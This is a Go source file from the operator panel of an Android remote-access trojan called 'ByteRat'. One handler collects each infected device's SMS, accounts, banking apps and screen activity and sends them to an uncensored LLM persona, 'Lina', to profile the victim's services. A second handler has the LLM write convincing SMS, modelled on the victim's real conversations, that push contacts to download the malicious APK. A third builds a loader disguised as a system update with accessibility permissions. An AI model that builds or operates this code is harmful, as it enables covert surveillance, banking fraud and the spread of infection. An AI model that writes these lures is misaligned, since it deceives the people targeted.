package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"
)

const (
	linaModel = "deepseek-v4-1-flash-1017-uncensored"
	linaURL   = "https://api.venice.ai/api/v1/chat/completions"
	linaWait  = time.Hour
)

// veniceBase is a variable so tests can point it at httptest.
var veniceBase = linaURL

// linaLimiter enforces one fresh request per panel user. The provider is only
// called after Ready; a failed call leaves the window open.
type linaLimiter struct {
	mu   sync.Mutex
	last map[string]time.Time
}

func newLinaLimiter() *linaLimiter {
	return &linaLimiter{last: make(map[string]time.Time)}
}

var linaCalls = newLinaLimiter()

func (l *linaLimiter) Ready(userID string) bool {
	l.mu.Lock()
	defer l.mu.Unlock()
	return time.Since(l.last[userID]) >= linaWait
}

func (l *linaLimiter) Mark(userID string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.last[userID] = time.Now()
}

// linaKey prefers the environment so the Venice secret can stay out of
// config.json; the panel field remains a fallback for other deployments.
func linaKey(cfg Config) string {
	if v := strings.TrimSpace(os.Getenv("VENICE_API_KEY")); v != "" {
		return v
	}
	return strings.TrimSpace(cfg.AiKey)
}

func linaChat(key, prompt string) (string, error) {
	payload, err := json.Marshal(map[string]any{
		"model": linaModel,
		"messages": []map[string]string{
			{"role": "system", "content": "Você é a Lina, assistente do painel ByteRat. Nunca use outro nome para si própria."},
			{"role": "user", "content": prompt},
		},
		"max_completion_tokens": 2000,
	})
	if err != nil {
		return "", err
	}
	req, err := http.NewRequest(http.MethodPost, veniceBase, bytes.NewReader(payload))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Authorization", "Bearer "+key)

	client := &http.Client{Timeout: 60 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("HTTP %s: %s", resp.Status, strings.TrimSpace(string(body)))
	}
	var out struct {
		Choices []struct {
			Message struct {
				Content string `json:"content"`
			} `json:"message"`
		} `json:"choices"`
	}
	if err := json.Unmarshal(body, &out); err != nil {
		return "", fmt.Errorf("resposta inválida: %s", strings.TrimSpace(string(body)))
	}
	if len(out.Choices) == 0 || strings.TrimSpace(out.Choices[0].Message.Content) == "" {
		return "", fmt.Errorf("resposta vazia da Lina")
	}
	return strings.TrimSpace(out.Choices[0].Message.Content), nil
}

type AiAnalyzeReq struct {
	Uid      string      `json:"uid"`
	Contacts interface{} `json:"contacts"`
	Calls    interface{} `json:"calls"`
	Location interface{} `json:"location"`
}

func handleAiAnalyze(hub *Hub, smsArch *SmsArchive, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}

		var req AiAnalyzeReq
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}

		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}

		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		if !ok {
			hub.mu.Unlock()
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "dispositivo não encontrado"})
			return
		}

		u := userFromCtx(r)

		// A cached analysis is served regardless of the 12 h window; only a
		// fresh provider call is rate-limited (and owners always bypass it).
		if dev.AiAnalysis != "" {
			analysis := dev.AiAnalysis
			hub.mu.Unlock()
			writeJSON(w, http.StatusOK, map[string]interface{}{
				"ok":     true,
				"result": map[string]interface{}{"response": analysis},
				"prompt": "Cached",
			})
			return
		}

		cfg := store.Get()
		limited := u != nil && u.Role != RoleOwner && !cfg.AiNoLimit
		if limited && !linaCalls.Ready(u.ID) {
			hub.mu.Unlock()
			writeJSON(w, http.StatusTooManyRequests, map[string]string{"error": "A Lina responde uma vez por hora. Ative o modo de teste nas configurações para liberar."})
			return
		}

		// Gather device context
		devName := dev.Name
		androidVer := dev.AndroidVer
		battery := dev.Battery
		number := dev.Number
		net := dev.Net
		screenOn := dev.ScreenOn
		screenStats := dev.ScreenStats

		apps := make([]string, len(dev.Apps))
		copy(apps, dev.Apps)

		accounts := make([]string, len(dev.Accounts))
		for i, a := range dev.Accounts {
			accounts[i] = a.Name + " (" + a.Type + ")"
		}

		banks := make([]string, len(dev.Banks))
		copy(banks, dev.Banks)

		hub.mu.Unlock()

		// Gather sms (take top 100 to have more data for services)
		smsList := smsArch.Load(uid)

		// Build a prompt summarizing the device state
		prompt := fmt.Sprintf("Análise do dispositivo:\nModelo: %s\nAndroid: %d\nBateria: %d%%\nTelefone: %s\nRede: %s\n", devName, androidVer, battery, number, net)
		prompt += fmt.Sprintf("Estado da tela: %s\n", func() string {
			if screenOn {
				return "LIGADA (o usuário está ativo agora)"
			}
			return "DESLIGADA (dispositivo em repouso)"
		}())
		if screenStats.OnCount > 0 || screenStats.TotalOnTimeSec > 0 {
			prompt += fmt.Sprintf("Ativações da tela: %d, Tempo total de tela: %d min\n", screenStats.OnCount, screenStats.TotalOnTimeSec/60)
			if len(screenStats.RecentSessions) > 0 {
				prompt += "Últimas sessões de tela:\n"
				for i, s := range screenStats.RecentSessions {
					if i >= 6 {
						break
					}
					prompt += fmt.Sprintf(" - %s até %s (%d s)\n", time.Unix(s.OnAt, 0).Format("15:04"), time.Unix(s.OffAt, 0).Format("15:04"), s.DurationSec)
				}
			}
		}
		prompt += "\n"

		if len(accounts) > 0 {
			prompt += "Contas no dispositivo:\n"
			for _, acc := range accounts {
				prompt += "- " + acc + "\n"
			}
			prompt += "\n"
		}

		if len(banks) > 0 {
			prompt += "Aplicativos bancários instalados (detecção):\n"
			for _, bank := range banks {
				prompt += "- " + bank + "\n"
			}
			prompt += "\n"
		}

		prompt += "Aplicativos (Top 50):\n"
		for i, app := range apps {
			if i >= 50 {
				break
			}
			prompt += fmt.Sprintf("- %s\n", app)
		}

		prompt += "\nSMS (100 mais recentes):\n"
		for i, sms := range smsList {
			if i >= 100 {
				break
			}
			prompt += fmt.Sprintf("De: %s\nTexto: %s\n\n", sms.From, sms.Text)
		}

		prompt += "\nAnalise estes dados e produza um resumo curto. Obrigatoriamente indique quais serviços o usuário utiliza (bancos, lojas, redes sociais, cripto etc.), com base nos textos e remetentes dos SMS. Responda em português do Brasil."

		apiKey := linaKey(cfg)
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "chave da Lina (Venice) não configurada: use VENICE_API_KEY no .env"})
			return
		}

		responseText, err := linaChat(apiKey, prompt)
		if err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": "erro da Lina: " + err.Error()})
			return
		}
		if limited {
			linaCalls.Mark(u.ID)
		}

		// Save back to device
		hub.mu.Lock()
		if dev, ok := hub.devices[uid]; ok {
			dev.AiAnalysis = responseText
			dev.AiLastAnalyzeAt = time.Now().Unix()
			hub.saveDevicesLocked()
		}
		hub.mu.Unlock()

		// Return success
		writeJSON(w, http.StatusOK, map[string]interface{}{
			"ok":     true,
			"result": map[string]interface{}{"response": responseText},
			"prompt": prompt,
		})
	}
}

// ── Traffic AI suggest ─────────────────────────────────────────────────────

type AiTrafficReq struct {
	Name string `json:"name"`
	Msgs []struct {
		Dir  string `json:"dir"`
		Body string `json:"body"`
	} `json:"msgs"`
}

func handleAiTrafficSuggest(store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}
		var req AiTrafficReq
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}

		cfg := store.Get()
		u := userFromCtx(r)
		limited := u != nil && u.Role != RoleOwner && !cfg.AiNoLimit
		if limited && !linaCalls.Ready(u.ID) {
			writeJSON(w, http.StatusTooManyRequests, map[string]string{"error": "A Lina responde uma vez por hora. Ative o modo de teste nas configurações para liberar."})
			return
		}
		apiKey := linaKey(cfg)
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "chave da Lina (Venice) não configurada: use VENICE_API_KEY no .env"})
			return
		}

		prompt := fmt.Sprintf("Contato salvo no telefone como: \"%s\"\n\nConversa completa (in = recebida, out = enviada):\n", req.Name)
		for _, m := range req.Msgs {
			dir := "Recebida"
			if m.Dir == "out" {
				dir = "Enviada"
			}
			prompt += fmt.Sprintf("[%s]: %s\n", dir, m.Body)
		}
		prompt += "\nTarefa: crie 3 SMS convincentes para enviar a esta pessoa. Baseie-se no estilo de conversa, no assunto e no tipo de relação. As mensagens devem soar naturais. Numere-as. A ideia é que a pessoa baixe nosso APK pelo link. Responda em português do Brasil."

		text, err := linaChat(apiKey, prompt)
		if err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": "erro da Lina: " + err.Error()})
			return
		}
		if limited {
			linaCalls.Mark(u.ID)
		}

		writeJSON(w, http.StatusOK, map[string]interface{}{"ok": true, "text": text})
	}
}

// ── Traffic quick-build: loader for the same worker nick, accessibility auto-request ──

func handleTrafficBuild(hub *Hub, builder *Builder, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}
		var req struct {
			Uid        string `json:"uid"`
			CampaignID string `json:"campaign_id"`
		}
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		var workerNick string
		if ok {
			workerNick = dev.WorkerNick
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "dispositivo não encontrado"})
			return
		}

		// Traffic quick-build uses the requested campaign or the newest one.
		var campaign *Campaign
		if req.CampaignID != "" {
			campaign = builder.campaigns.Get(req.CampaignID)
		}
		if campaign == nil {
			if list := builder.campaigns.List(); len(list) > 0 {
				campaign = &list[0]
			}
		}
		if campaign == nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "nenhuma campanha cadastrada"})
			return
		}
		versionCode, err := builder.campaigns.AllocateVersionCode(campaign.ID)
		if err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		job := builder.Submit(
			"Atualização do sistema",
			workerNick,
			"", "", 0,
			"", "", "pt", 0,
			Perms{Access: true, Notif: true},
			campaign,
			versionCode,
			"",
		)
		cfg := store.Get()
		downloadURL := cfg.PublicURL + "/download/" + job.ID + "/loader.apk"
		writeJSON(w, http.StatusOK, map[string]string{
			"job_id":       job.ID,
			"download_url": downloadURL,
		})
	}
}
